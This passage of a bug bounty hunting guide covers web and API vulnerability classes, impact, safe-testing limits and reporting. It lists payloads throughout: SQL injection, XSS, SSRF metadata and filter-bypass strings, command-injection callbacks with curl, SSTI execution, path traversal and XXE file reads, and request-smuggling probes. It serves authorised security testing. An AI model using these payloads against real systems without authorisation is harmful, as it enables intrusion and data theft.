**What this is** Recon turned into a ranked list, so the next session starts with a decision.

**Try this**

1. **One sheet, one row per thing worth testing:**

| Column | What goes in it |
|---|---|
| Asset | host or app or API, one per row |
| Type | web, api, mobile, cloud, infra |
| Tech | framework, server, auth provider |
| Auth needed | none, user, admin, unknown |
| Feature | the one feature that makes it interesting |
| Why interesting | one short sentence, in your words |
| Priority | 1 (hunt now) to 3 (later) |
| Status | not looked, looking, dead end, finding |

2. **Rank by:** data behind a login over a public page, money over everything, new features over old, complex over simple, admin and internal over customer-facing, old forgotten apps over shiny ones.
3. **Work top down.** Don't open row 12 while row 1 is unfinished.
4. **Update status every session**, with one line on what was tested.

**Hit looks like** Top five rows all dead ends is your signal to drop the target ([2.5](#25-when-to-drop-a-target)). Five hundred rows means you'll never open it.

## Part 5: Hunting web

The web bug classes, roughly in order of what pays.

### 5.1 The first 20 minutes on a new app

**What this is** Deciding where the bugs are before you run a tool.

**Try this**

1. **Two accounts**, plus a second org if there is one.
2. **Click every feature once.** Note what creates, shares, exports, invites, moves money.
3. **Read the network tab.** The app is a UI over an API, and the API is the target.
4. **Read the URLs.** `/org/123/invite`: numbers are ids to swap, slugs are names to guess.
5. **Invite a low-role user** and watch what the UI hides. Hidden UI means a server-side check to test.

**Hit looks like** Features with data and permissions pay; static pages don't. Every share, invite and export is an access control test.

**Prove it** The feature list, the API call behind each, the role model.

### 5.2 Authentication flows

**What this is** Register, login, reset, MFA, OAuth. Takeover is the payout.

**Try this**

1. **Enumerate:** register an existing email, reset one, log in with a wrong password. Compare status, body, timing.
2. **Attack reset:** short or predictable token, token not tied to the user (change the email, keep the token), reusable token, `X-Forwarded-Host` in the link, token leaked via `Referer`.
3. **Bypass MFA:** check missing on one endpoint, code brute force, code reuse, code in the response, "disable MFA" without re-auth, session issued before verification.
4. **Break OAuth:** `redirect_uri` manipulation, missing `state`, `response_type=token` in the fragment, weak `scope`, victim's email pre-registered at the provider.
5. **Replay the cookie after logout**, and send 20 wrong passwords on your own account to see what stops you.

**Hit looks like** A reset token not tied to the user is takeover, and that's the report. Enumeration alone is low; with no login limit it's a chain.

**Prove it** Both accounts, the bypass request, a numbered reproduction or video with timestamps.

**Severity** High to critical for takeover, medium for a single-endpoint MFA bypass.

### 5.3 Sessions and tokens

**What this is** How the app identifies a user, and the gap between identified and authorised.

**Try this**

1. **Read the cookie:** `HttpOnly`, `Secure`, `SameSite`, scope, expiry.
2. **Decode the JWT.** What does the server trust unchecked: `role`, `tenant`, `scope`, `exp`?
3. **Test the failures:** `alg:none`, HS256 with a weak secret (crack offline), RS256 to HS256 confusion, `kid` traversal, claim tampering.
4. **Session fixation:** grab an id before login, log in, see if it survives.
5. **Replay the cookie** after logout, a password change, account deletion. Try a staging token against production.

**Hit looks like** The finding is what the token lets you do. `role` in a trusted JWT is escalation, so prove it by reaching an admin endpoint.

**Prove it** The decoded token, the tampered token, the response that accepted it, the endpoint that shows the privilege.

**Severity** Critical for tampering that reaches admin or other users' data, medium for sessions surviving logout.

### 5.4 Access control (IDOR, BOLA, privilege escalation)

**What this is** Reaching data or actions that belong to someone else. Highest paying class, least clever payload.

**Try this**

1. **Two accounts, A and B**, in different orgs. Replay every A request with B's ids.
2. **Create as B, request as A**, one change per request: path id, body id, header id.
3. **Try the id shapes:** integers, UUIDv1, short hashes, slugs, base64 of an integer, ids leaked in member lists and exports.
4. **Try the nested path** `/org/1/user/2` where you're in org 1 and user 2 isn't, and the batch `?ids=1,2,3`. Filters often miss both.
5. **Escalate:** admin paths from JS (`/api/admin/*`, `/internal/*`), `PUT`/`PATCH`/`DELETE` on someone else's object, and `role`, `is_admin`, `org_id` in profile and invite requests.

**Hit looks like** A 200 with someone else's data, not a status code. One record, then stop. Invoices, files or an admin action are high; a name and email is low.

**Prove it** A's request with B's id, the response with B's data, one blurred screenshot, a sentence on scale.

**Severity** High for another user's PII, critical for another tenant's data or an admin action.

### 5.5 XSS

**What this is** Your JavaScript running in someone else's browser where it matters.

**Try this**

1. **Send a unique marker** and find where it lands: body, attribute, script, JSON, header.
2. **Payload by context:** `<img src=x onerror=alert(1)>` in HTML; `" onmouseover="alert(1)` in an attribute; `</script><script>alert(1)</script>` or `'-alert(1)-'` in a script; `javascript:alert(1)` in `href`.
3. **`<` encoded everywhere?** Find another sink instead of another payload.
4. **Go blind where staff read data:** tickets, feedback, user-agent, referer, file names. Payload calls back with the DOM and cookies.
5. **Push past the WAF:** case, entities, `onpointerover`, `<details open ontoggle=`. **Trace DOM XSS** from `innerHTML`, `eval`, `document.write` back to `location`, `postMessage`, `localStorage`.
6. **Prove impact past `alert(1)`:** read the session, read the CSRF token, act as the victim.

**Hit looks like** Stored XSS in an admin panel is the best kind: it runs with admin rights. Self-XSS pays nothing. XSS behind auth that only the victim reaches still counts.

**Prove it** The request, the response with the payload in context, a screenshot of the alert, what an attacker gains.

**Severity** Low for reflected with no session access, medium for stored on a normal page, high for admin context or token theft.

### 5.6 SQL injection

**What this is** Getting the database to answer questions it shouldn't.

**Try this**

1. **Quote, then a boolean pair:** `'`, `' AND 1=1-- -` against `' AND 1=2-- -`.
2. **Then time:** `'||pg_sleep(5)-- -` or `';WAITFOR DELAY '0:0:5'-- -`. Three clean requests first: a one-off delay is not proof.
3. **Fingerprint the database** from errors or behaviour: MySQL, Postgres, MSSQL, Oracle, SQLite.
4. **Prove with a read, not a dump:** `UNION SELECT` a constant, then `version()`, then one named column. Stop there.
5. **Second order:** store the payload in a profile field, then trigger the admin report that uses it.
6. **sqlmap to confirm only:** `--level 2 --risk 1 --technique=BEUST --delay 2`, never `--dump`.

**Hit looks like** A boolean difference is enough to report. An error leaking the query is disclosure on its own. ORM apps still fall through raw queries, order-by params and search.

**Prove it** The request, the true/false pair or the delay timings, the fingerprint, one row if you did a union read.

**Severity** Critical for confirmed injection with data access, high for blind with control, medium for a query leak.

### 5.7 SSRF

**What this is** Making the server send a request you control.

**Try this**

1. **Point it at your listener first.** A Collaborator hostname in the URL field proves the fetch.
2. **Point it inward:** `http://127.0.0.1/`, `http://[::1]/`, `http://169.254.169.254/latest/meta-data/`, `http://metadata.google.internal/computeMetadata/v1/` (+ `Metadata-Flavor: Google`), Azure `169.254.169.254/metadata/instance?api-version=2021-02-01` (+ `Metadata: true`), then internal ranges on 6379, 9200, 8500, 2375, 8080.
3. **Break the filter:** `127.1`, `0.0.0.0`, `2130706433`, `017700000001`, `127.0.0.1.nip.io`, `[::ffff:127.0.0.1]`, `127.0.0.1:80@evil.com`, `evil.com#@127.0.0.1`.
4. **Use a redirect:** a URL on your server that 302s to `169.254.169.254` beats first-hop-only filters. Or DNS rebinding (`rebind.network`).
5. **Read the metadata path** `iam/security-credentials/` and stop there.

**Hit looks like** A callback alone is medium. Metadata credentials are the top of the ladder: with keys you stop and report. A Redis error or Elasticsearch banner is proof of internal access.

**Prove it** The request, the callback log with timestamps and source IP, the internal response (redacted).

**Severity** Critical for metadata or full-read internal services, high for admin interfaces, medium for blind with a callback.

### 5.8 Command injection and SSTI

**What this is** Turning an input into code the server runs.

**Try this**

1. **Arithmetic first:** `; sleep 5`, `| sleep 5`, `&& sleep 5`, `$(sleep 5)`, backticks.
2. **Then a callback:** `; nslookup my.collab.host` or `; curl http://my.collab.host`.
3. **SSTI tree:** `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `{7*7}`. A `49` means it evaluated. `{{7*'7'}}` gives `7777777` on Twig, `49` on Jinja2.
4. **Escalate by reading only:** Jinja2 `{{config}}`, `{{self.__init__.__globals__}}`; Freemarker `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`.
5. **Test every field that reaches a document:** invoice notes, PDF headers, labels, email templates. A worker may have more permissions than the web process.

**Hit looks like** `id`, `whoami`, `hostname`, `uname -a`. That's the whole list: no writes, no reverse shells. SSTI is missed because people test `{{7*7}}` in HTML when the template is in an email.

**Prove it** The request, the timing or callback, the command output, the engine name.

**Severity** Critical. Object access through SSTI is critical; arithmetic only is high.

### 5.9 File upload and path traversal

**What this is** A file you control on their server where it executes, or a file you shouldn't read.

**Try this**

1. **Upload a `.txt` and a real `.png` first.** Note the stored URL and where it's served from.
2. **Break the extension:** `.php`, `.php5`, `.phtml`, `.jsp`, `.aspx`, `.svg`, `.html`, then `shell.php.jpg`, `shell.jpg.php`, `shell.php%00.jpg`, `shell.PHP`.
3. **Break the content type and magic bytes:** `Content-Type: image/png` with PHP inside, `GIF89a` followed by code, polyglots.
4. **Traverse every path-like parameter:** `../../../../etc/passwd`, `..%2f..%2f`, `....//....//`, `..\..\`, then read `.env`, `config.php`, `/proc/self/environ`.
5. **Check the resize pipeline.** Re-encoding may kill the payload; if it doesn't re-encode, the original sits on disk. A separate user-content domain is safe; their own origin is not.

**Hit looks like** A stored file that executes is RCE; one that renders is stored XSS. Traversal to `/etc/passwd` is proof, not the goal: the goal is config with credentials.

**Prove it** The upload request, the stored URL, the output of the executed file, the request that read a local file.

**Severity** Critical for code execution, high for reading config or secrets, medium for HTML/SVG XSS.

### 5.10 XXE and unsafe deserialisation

**What this is** Making the parser do more than parse.

**Try this**

1. **Send an external entity at your listener:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://my.collab.host/x">]>
<foo>&xxe;</foo>
```

2. **Read a file** if it resolves: `<!ENTITY xxe SYSTEM "file:///etc/passwd">`. Blind needs a parameter entity and an OOB DTD.
3. **Try unexpected places:** SVG upload, DOCX re-zipped with a DOCTYPE, SAML assertions, JSON endpoints forced to `application/xml`, an entity pointing at `169.254.169.254`.
4. **Deserialisation formats:** `rO0AB`/`aced0005` Java, `O:8:"stdClass"` PHP, pickle, .NET `ViewState`. Look at cookies, hidden fields, base64 blobs.
5. **Prove with a harmless gadget:** a DNS lookup from `ysoserial`, `phpggc` or `ysoserial.net`.

**Hit looks like** A file read is high unless the file has credentials. Blind XXE with OOB exfiltration is a full finding. Deserialisation on a public endpoint is critical but breaks things, so prove with a callback.

**Prove it** The XML payload, the response with the file content or the OOB log, the blob and gadget.

**Severity** Critical for RCE through deserialisation, high for a sensitive file read, medium for a blind callback.

### 5.11 Business logic

**What this is** Making the app do what it never meant to, with valid requests only.

**Try this**

1. **Write the flow down:** register, verify, choose plan, pay, use. What does the server assume happened before each step?
2. **Skip steps.** Call the final endpoint directly, call step 3 before step 2, send "confirm payment" without paying.
3. **Abuse quantity and price:** `-1`, `0`, `0.01`, `1e10`, extra decimals, currency swap, plan id swap, coupon twice, stacked coupons, another product's coupon.
4. **Abuse trials, credits, invites:** trial, cancel, trial again; transfer credits; spend one from two tabs; accept an invite into another org; keep access after removal.
5. **Beat client-side limits and attack the accounting:** UI caps at 5 means send 500; two refunds on one order; a refund bigger than the payment.

**Hit looks like** Financial impact is the report: "unlimited credits at $10 each, in a loop" pays; "I got 100 free credits" is a story. This class gets closed as "by design", so have the sentence that shows what it costs them.

**Prove it** The requests in order with the account state at each step, a short video, the impact with numbers.

**Severity** Critical for unlimited money or credits, high for a one-off discount or workflow bypass.

### 5.12 Race conditions

**What this is** The same request many times at the same instant, for an effect intended once.

**Try this**

1. **Find a check-then-act rule:** coupon, gift card, referral, one-time code, withdrawal, vote, invite acceptance, one free trial, OTP verify.
2. **Send a parallel burst.** Burp's "send group in parallel" (single-packet attack) on HTTP/2; otherwise Turbo Intruder or 20-50 threads.
3. **Count the effect, not the responses.** Twenty 200s mean nothing; twenty credits is the finding.
4. **Do the two-request version:** two accounts, one coupon, one code, sent together. Same for OTP reuse: 20 parallel submissions of one code.
5. **Test the limit overrun:** "max 3 per user" with 20 parallel requests that all pass.

**Hit looks like** The bug is the double effect: check the balance, count or list afterwards. HTTP/2 single-packet is what lands on modern stacks.

**Prove it** The requests with timestamps, the before and after state, the endpoint. A short recording of the burst.

**Severity** High for money or credits, medium for business limits. Never race shared data you don't own.

### 5.13 Cache poisoning and host header

**What this is** A bad response cached for everyone, or an app that trusts a host you control.

**Try this**

1. **Change the host and watch:** `Host: evil.com`, then `X-Forwarded-Host`, `X-Forwarded-For`, `X-Host`, `X-Original-URL`, `Forwarded`.
2. **Look for reflection.** `evil.com` in a reset link is takeover; an absolute redirect to it is an open redirect.
3. **Confirm the cache** with two identical requests, comparing `Age`, `X-Cache`, `CF-Cache-Status`.
4. **Find an unkeyed input**, poison with a marker (`test123`), then request without the header. Marker back means poisoned.
5. **Escalate** to a script or another user's content. Cache deception is the other direction: get `/account` cached by requesting `/account.css`.

**Hit looks like** A reflected host with no cache is still a finding if it lands in a reset link. Poisoning your own response isn't poisoning everyone: show a fresh session getting it.

**Prove it** The request with the unkeyed header, the cached response with the marker, a clean session getting it.

**Severity** High for poisoning all users or host header takeover, medium for deception of your own page.

### 5.14 Request smuggling

**What this is** Front-end and back-end disagreeing about where a request ends.

**Try this**

1. **Confirm two servers with different parsing.** CDN or load balancer plus a different server behind it.
2. **Probe CL.TE and TE.CL:**

```
CL.TE probe:
POST / HTTP/1.1
Host: target
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

```
TE.CL probe:
POST / HTTP/1.1
Host: target
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

3. **Use a tool:** Burp's HTTP Request Smuggler or `smuggler.py`. Manual timing is noisy.
4. **Prove it with a detectable effect.** Smuggle a request to a non-existent path and see a 404 in the next response.
5. **Try HTTP/2 downgrade variants:** header casing, `Transfer-Encoding` through `:path`.

**Hit looks like** The most dangerous class to test on production: a successful smuggle touches other users' requests. One probe, one proof, then stop.

**Prove it** The raw request pair, the response showing the effect, the timing.

**Severity** Critical when it lands, high if it only causes desync errors.

### 5.15 CORS and postMessage

**What this is** Reading data across origins, or getting a page to trust a message it shouldn't.

**Try this**

1. **Send an `Origin` and read the response:** `curl -s -I https://api.example.com/me -H 'Origin: https://evil.com'`.
2. **Look for the bad patterns:** reflected origin with `Allow-Credentials: true` is full read; `null` accepted is a bug; a regex trusting any subdomain means any takeover becomes a full read.
3. **Confirm in a browser:** a page that fetches with `credentials: 'include'` and prints the response. Check the preflight too.
4. **Grep `addEventListener('message'`** and read what it does with `event.data`, and whether it checks `event.origin`.
5. **Post a message from another origin** via an iframe. Payload reaching `eval`, `innerHTML` or a redirect is the bug. Also check `targetOrigin: '*'` with a token.

**Hit looks like** CORS without credentials isn't a bug. The finding is credentials plus a reflected or wildcard origin, and the impact sentence is what pays.

**Prove it** The headers, a working HTML PoC, a screenshot of the stolen data. For postMessage, the listener code and the message at the sink.

**Severity** High for credentialed reads of sensitive data or postMessage to XSS, medium for low-sensitivity data.

### 5.16 CSRF and clickjacking

**What this is** Making the victim's browser do something they didn't intend.

**Try this**

1. **Check the token:** exists, tied to the session, actually verified. Remove it, then send a wrong one.
2. **Check `SameSite`.** `Lax` blocks most cross-site POSTs; `None` without `Secure`, or no attribute, is the opening.
3. **Change the method:** `GET`, `PUT`, or `POST` with `Content-Type: text/plain` (no preflight). If it accepts form encoding, a plain HTML form works.
4. **Build the PoC** and prove the effect with a second account.
5. **For clickjacking, check `X-Frame-Options` and CSP `frame-ancestors`**, frame it, and see if a click does something valuable.

**Hit looks like** CSRF on a state change is real; CSRF on logout is not. Clickjacking alone is low unless the framed action is sensitive (2FA disable, payment approval, OAuth consent).

**Prove it** The PoC HTML, a video of the action on the victim account, the request showing the missing protection.

**Severity** Medium for a sensitive action, high if it leads to takeover, low for clickjacking with nothing sensitive.

### 5.17 Open redirect and information disclosure

**What this is** Two cheap classes and two of the most rejected.

**Try this**

1. **Send an absolute URL** in `?next=`, `?redirect=`, `?return=`, `?url=`, `?continue=`, logout links, SSO callbacks.
2. **Break the filter:** `//evil.com`, `https://target.com@evil.com`, `https://evil.com#target.com`, `\/\/evil.com`, `https://target.com.evil.com`, `%2f%2fevil.com`, `?next=/redirect?url=//evil.com`.
3. **Test the DOM redirect:** `location.href = params.get('next')`.
4. **Fetch the disclosure suspects:** `/actuator/env`, `/.git/config`, `/.env`, `/phpinfo.php`, `/server-status`, `/debug/vars`, `/v2/api-docs`.
5. **Trigger errors** with a bad type, huge number, malformed JSON, then read the stack trace. Look for `.map` files and a `.git` directory you can rebuild.

**Hit looks like** Open redirect alone is low or out of scope; in an auth flow it's a chain. A version number is nothing, a database password is critical. `.git` exposure is high: whole source and history.

**Prove it** For redirects, the request, the `Location` header and the landing URL. For disclosure, the URL and the response with values redacted.

**Severity** Critical for `.git` or `.env` with live credentials, high for debug endpoints with secrets, low for a banner.

## Part 6: Hunting APIs

The API is where the app's rules live. If there's a web app and a mobile app, the API is the weaker one.

### 6.1 API recon

**What this is** Every API version and the exact shape of its requests. Most API bugs come from comparing versions.

**Try this**

1. **Read the docs.** They list params the UI never uses, and that list is the attack surface.
2. **Pull the spec:**

```bash
for p in swagger.json openapi.json api-docs v2/api-docs api/swagger.json; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "https://api.example.com/$p"
done
```

3. **Compare versions.** `/api/v1/users/1` and `/api/v2/users/1` as two different users. Old versions often lack the check the new one added.
4. **Watch the mobile app.** It calls endpoints and fields the web app never uses.
5. **Walk the methods:** `OPTIONS`, then `GET`, `POST`, `PUT`, `PATCH`, `DELETE`. Some skip the auth middleware.
6. **Change the content type.** JSON, form, XML: a different parser means different validation.
7. **Read the errors.** Inconsistent error shapes leak stack traces and internal names.

**Hit looks like** Version drift: `/v1` deprecated but live, no rate limit, no authorization check. An exposed spec is low on its own.

**Prove it** An endpoint list per version with the params each accepts and the auth each requires.

### 6.2 BOLA and BFLA

**What this is** Object-level and function-level authorization: the top two API risks and the best payers.

**Try this**

1. **Two accounts in two orgs.**
2. **Collect ids as B** from B's own requests.
3. **Replay as A**, one change per request: path id, body id, header id.
4. **Try every position:** `/api/orders/{id}`, `/api/orders?order_id={id}`, `{"order_id": id}`, `/api/users/{id}/orders`.
5. **Try the nested form:** `/api/orgs/{myOrg}/users/{theirUser}`. The check may only cover the first id.
6. **Try the batch form:** `?ids=1,2,3` or a JSON array.
7. **Try the write methods.** `PATCH` and `DELETE` on B's object.
8. **Find admin endpoints** in JS or by guessing `/api/admin/`, `/api/internal/`, `/api/staff/`, then call them as a normal user.
9. **Test role downgrade:** demote your own admin, replay the old token.
10. **Try `X-Original-URL` / `X-Rewrite-URL`** on a 403.

**Hit looks like** The proof is data that isn't yours, not a status code. BFLA on a read is high, on a write is critical.

**Prove it** A's request with B's id, the response with B's data, one blurred screenshot, a sentence on scale.

**Severity** Critical for cross-tenant data or admin actions, high for another user's PII.

### 6.3 Mass assignment

**What this is** Sending fields the client never sends and getting them accepted.

**Try this**

1. **Get the object shape** from `GET /api/users/me` and copy every field.
2. **Send them all back** on `PATCH`: `{"role":"admin","is_verified":true,"plan":"enterprise","credits":99999}`. Then `GET` again.
3. **Add the fields that aren't in the response:** `is_admin`, `is_staff`, `permissions`, `roles`, `org_id`, `tenant_id`, `account_type`, `email_verified`, `mfa_enabled`, `balance`.
4. **Change the type:** `"role": ["admin"]`, `{"role":{"id":1}}`.
5. **Wrap it:** `{"profile":{"role":"admin"}}` sometimes skips the serializer.
6. **Try registration, invite and import paths.** Importers are the least defended write path.

**Hit looks like** Only a finding when the field does something: `nickname` is nothing, `role` is critical. Check the effect, not the response, because the server may echo your input and ignore it.

**Prove it** The update request, the follow-up `GET` showing it persisted, the request proving the privilege works.

**Severity** Critical for role or tenant change, high for bypassing payment or verification.

### 6.4 GraphQL

**What this is** Using GraphQL's flexibility against it.

**Try this**

1. **Introspect:**

```graphql
{__schema{types{name fields{name type{name kind ofType{name}}}}}}
```

2. **If introspection is off, use field suggestions.** A typo returns "did you mean" hints. Tools: `clairvoyance`, `graphql-cop`.
3. **Query another user's object by id** with the fields you need. Resolvers often forget the per-field check:

```graphql
{user(id:"<victim-id>"){email phone privateNotes}}
```

4. **Try the admin mutations** in the schema as a lower role.
5. **Test aliases** to beat a rate limit that counts HTTP requests:

```graphql
{mutation{a:login(user:"x",pass:"1"){token} b:login(user:"x",pass:"2"){token}}}
```

6. **Read the errors.** They leak field names, resolver paths and sometimes SQL.

**Hit looks like** Introspection alone is low; schema access plus a missing field check is the finding. BOLA in GraphQL is the same bug as in REST.

**Prove it** The schema fragment, the query that returned another user's data, the response, the aliased request.

**Severity** High for another user's data, critical if a mutation gives admin. Don't prove DoS with a huge query.

### 6.5 Rate limits, OTP and brute force

**What this is** The endpoint with no limit, used for something worth money.

**Try this**

1. **Count the limit.** 20 requests, then 100. Watch for 429s, captchas, lockouts, or nothing.
2. **Test the OTP space.** Six digits is a million values; 100 requests prove it, don't run the million.
3. **Test the bypass routes:** `X-Forwarded-For` rotation, a new session, the mobile API, param casing, HTTP/2 batching.
4. **Test reuse:** same code twice, same code on another account, code valid after ten wrong tries.
5. **Read the response difference.** "Invalid" versus "expired" plus no limit is a full bypass.
6. **Test the resend path** for sequential codes.
7. **Test the enumeration endpoints.** Username and email checks are usually unlimited by design.

**Hit looks like** Rate limiting alone is informational; what the missing limit lets you do is the finding. Enumeration plus a weak password policy plus no login limit is one chain, not three findings.

**Prove it** The request repeated N times with timestamps, the responses, the result. Keep the numbers small.

**Severity** High for OTP or password brute force with a real bypass, medium for enumeration into a user list. Never brute force real accounts.

### 6.6 Keys and tokens

**What this is** A key that shouldn't be public, or one that does more than it should.

**Try this**

1. **Classify before testing.** Stripe `pk_` vs `sk_`, Firebase web config vs service account, Maps browser vs server key. Most "leaked keys" are publishable.
2. **Test with one read:** `GET /me`, one list item, a `whoami`. Never a write.
3. **Check the scope.** One public dataset is nothing; the user table is critical.
4. **Test key confusion:** a JWT signed with a found key, a public key accepted as HMAC secret, an API key accepted as a session token.
5. **Check cloud key restrictions.** A Maps key with no referrer restriction can be billed by anyone: frame it as cost.
6. **Check Firebase:** `https://<project>.firebaseio.com/.json` returning data is a leak.
7. **Check CI:** tokens in Actions logs, `env` from a failed job, a registry token in a public image.

**Hit looks like** A live secret with sensitive read access, or unrestricted billing, is high. A publishable key is not a finding.

**Prove it** Where you found it, the one request, the response, the scope. Show only the last four characters.

**Severity** Critical for a live admin-scope secret, high for sensitive read or billing abuse.

## Part 7: Impact and judgement

Where a finding becomes a report, or dies before wasting anyone's time.

### 7.1 Proving impact

**What this is** Answering the only question triage asks: what can an attacker actually do?

**Try this**

1. **Walk the ladder and stop at the first true rung:** see something that isn't yours, change something that isn't yours, act as another user, act as an admin, execute code on their server, reach their internal network.
2. **Use your own two accounts.** A reaching B, both created by you, is the cleanest proof there is.
3. **Take one record, not a dump.** One row, one file, screenshot with values blurred.
4. **Show the difference, not the volume.** "This returns another user's data when I change the id" is complete.
5. **Write the attacker sentence:** "An attacker with any account can read any other user's invoices by changing one number, without special access." If it's true, the report is ready.
6. **Quantify only what the program states.** Otherwise say "any user".

**Hit looks like** A bug needing an unlikely precondition is still valid, but say the precondition in the first line. A bug that only affects your own account, or needs an attacker who is already admin, isn't impact.

**Prove it** The one request and one response that show the impact, plus the attacker sentence.

### 7.2 Chaining bugs

**What this is** Two low findings turned into one real attack, without inventing steps.

**Try this**

1. **Write what each bug gives you.** Open redirect gives a trusted URL. Self-XSS gives script in your own session. SSRF gives a request from their network.
2. **Find the bridge:** what turns A's output into B's input. A URL, a token, a file, a request, a user action.
3. **Test the chain end to end with your own accounts**, including the victim click.
4. **Check every link is real.** One assumed step makes the whole chain a fantasy.
5. **Use the known pairs:** open redirect plus OAuth `redirect_uri` is token theft; host header plus reset is takeover; self-XSS plus CSRF is stored XSS; SSRF plus metadata is credentials; IDOR plus an email field is a phishing list; cache poisoning plus reflected XSS is XSS for everyone; CORS plus subdomain takeover is authenticated reads.

**Hit looks like** Report the chain as one finding with the steps in order, not three reports hoping the triager connects them. "Requires one click" is fine; "requires the victim to paste code" is self-XSS with extra steps.

**Prove it** The chain step by step, each step's request or screenshot, in one document. A short video is the strongest form.

### 7.3 Safe testing limits

**What this is** Knowing where to stop before stopping becomes a decision. The line never moves: proof, not damage.

**Try this**

1. **Stop at one record** of someone else's data.
2. **Stop at the first command output.** `id` is enough: no shell, no writes, no persistence.
3. **Stop at the callback.** One DNS or HTTP hit proves SSRF, blind XSS or command injection.
4. **Stop at the login.** Default creds that work: log in, screenshot, log out.
5. **Stop at the first successful write.** One harmless object, deleted if you can.
6. **Stop when you feel the "one more thing" pull.** That's when people cause incidents.

**Hit looks like** Never delete or modify other people's data, email real users, use a found credential past one read, push a DoS past the first sign, or touch a connected system that isn't in scope. If you go too far, say it fast: what you did, when, what it affected, what you did to undo it.

**Prove it** Everything gets proven with accounts you created. That one rule prevents almost every incident a hunter can cause.

### 7.4 False positives

**What this is** Killing bad findings before they cost you a report. Every N/A costs credibility.

**Try this**

1. **Reproduce from a clean session:** new browser, new login, no cached state.
2. **Try a second account.** Works for yours only means a bug in your data.
3. **Check the data is private.** A name and avatar from a public profile isn't a leak.
4. **Check you didn't cause it.** Your own earlier request may have created that state.
5. **Read the body, not the status.** A 200 with `{"error":"forbidden"}` is a 403 in a costume.
6. **Check the endpoint is still used.** A dead 2019 endpoint may be worthless or the find of the month.
7. **Check the browser and the WAF.** An extension can fake an XSS; a Cloudflare 403 isn't an access control bug.
8. **Re-read the exclusions**, then ask: would a real attacker with no special access do this in one step?

**Hit looks like** The classic set: HTML-encoded reflection, a 403 that becomes 200 on an empty page, `ACAO: *` on a public endpoint, a missing `HttpOnly` with no XSS, a version header, clickjacking with nothing to click, a 20ms timing difference.

**Prove it** Can you write one sentence a busy security engineer would accept? If you need "in theory" or "could potentially", it isn't ready.

### 7.5 Not a bug

**What this is** The list that looks like findings and isn't.

**Try this**

1. **Skip missing headers:** no `X-Frame-Options` on a page with nothing to click, no HSTS, no `Referrer-Policy`, no `X-Content-Type-Options`.
2. **Skip cookie flags alone**, version disclosure, empty directory listings, autocomplete on password fields, CSRF on logout, rate limiting with no impact.
3. **Skip self-XSS, open redirect alone, clickjacking with no sensitive action, CORS `*` without credentials, missing SPF/DKIM/DMARC** with no demonstrated spoof.
4. **Skip theoretical DoS.** No program wants one proved.
5. **Treat as low at best:** account enumeration alone, verbose errors with nothing sensitive, exposed API docs, a plugin version with no exploit path.

**Hit looks like** The gap between bad practice and vulnerability is impact. If a real attacker gains nothing, it isn't a bug however untidy it looks.

**Prove it** Keep a personal list of what each program rejected and why. After twenty N/As the pattern is clear, and the pattern is what makes the next hundred reports pay.

## Part 8: Reporting

The bug is half the work. The report decides whether you get paid.

### 8.1 Report anatomy

**What this is** A report a busy triager can read in two minutes and reproduce in five.

**Try this**

1. **Title:** one line, what and where. `IDOR in /api/v2/invoices lets any user read another org's invoices`.
2. **Summary:** three sentences. What the app does wrong, what an attacker does, what it means.
3. **Steps to reproduce:** numbered and exact, every request and value in order, starting from "log in as user A".
4. **Impact:** the attacker sentence plus what a real attacker does with it.
5. **Evidence:** raw requests and responses, screenshots, video, redacted.
6. **Affected asset:** exact host and endpoint, matching the scope list.
7. **Remediation:** one or two lines. Optional, and it shows you understood the bug.
8. **Notes:** preconditions and what you didn't test.

**Hit looks like** Short sentences, no drama: "any authenticated user can read any invoice" beats "a critical authorization bypass vulnerability was discovered". No "could potentially", exact values not descriptions, one bug per report, requests in code blocks.

**Prove it** Read it as the triager with 40 more in the queue. Can you reproduce it without asking a question? If not, fix it.

### 8.2 Titles and summaries

**What this is** The two things a triager reads first, and often the only two before a severity is set.

**Try this**

1. **Pattern:** `<bug class> in <exact location> allows <actor> to <impact>`. Under about 100 characters, no "urgent", no exclamation marks.
2. **Good:** `Password reset token is not bound to the user, allowing account takeover of any account`.
3. **Bad:** `Critical vulnerability found`, `IDOR`, `Authorization bypass in the API`, `XSS on example.com`.
4. **Summary, sentence one:** what the app does wrong. "The invoice endpoint authorizes the session but not the invoice's owner."
5. **Sentence two:** what an attacker does. "Any logged-in user can change the invoice id and receive another organization's invoice, including billing address and line items."
6. **Sentence three:** what it means. "This exposes billing data for every customer, with no special access required."

**Hit looks like** Impact in the title sets the severity conversation; impact in paragraph four gets rated P3 before anyone reads it. Don't inflate a name read into "full account takeover", and don't undersell a tenant read as "some data".

**Prove it** Read the top disclosed HackerOne reports. They read like bug reports, not blog posts.

### 8.3 Evidence and PoCs

**What this is** Everything a triager needs to reproduce it without asking, and without exposing anyone's data.

**Try this**

1. **Paste raw requests** with headers, cookies (redacted) and body, and raw responses trimmed to the proving part.
2. **Number the sequence** when state matters: request 1 creates, request 2 reads as the other user.
3. **Screenshot anything visual**, cropped to what matters.
4. **Record 30 to 60 seconds of video** for chains, races and timing.
5. **Ship a standalone HTML file** for CORS, CSRF, postMessage and clickjacking.
6. **Redact real names, emails, phones, addresses and cards**, keeping the structure (`user@example.com`). Redact your own tokens too.

**Hit looks like** Weak PoCs: a screenshot with no request behind it, a 40MB zip marked "see attached", steps that skip how you got the victim's id, a video with no URL bar. If it can't be reproduced in two minutes, it bounces back and you lose a week.

**Prove it** Evidence should be boring and complete. The exciting part is the impact sentence, and that's one line.

### 8.4 Impact and severity

**What this is** Rating the bug the way the program will, and making the case in one sentence.

**Try this**

1. **Count the four things that move severity:** what the attacker needs, what they get, whose data, how hard it is.
2. **Use the honest bands.** Critical: RCE, admin takeover, cross-tenant data at scale, cloud credentials. High: another user's sensitive data, single-user takeover, auth bypass, SQLi with data. Medium: limited exposure, stored XSS without session access, CSRF on a sensitive action, SSRF with internal reach but no read. Low: enumeration, mild logic bugs, clickjacking with a mild action. Informational: best practice.
3. **Write the case in their words:** "Any authenticated user can read any other organization's invoices. With roughly 40,000 organizations on the platform (per your pricing page), this exposes billing data for all of them."
4. **Add what an attacker does with it:** sell the data, target the biggest customers, social-engineer support.

**Hit looks like** Don't argue severity in the first message: state impact and let them rate it. CVSS is a tool, not an argument, and business context beats the score: a medium on payments can pay more than a high on a blog comment.

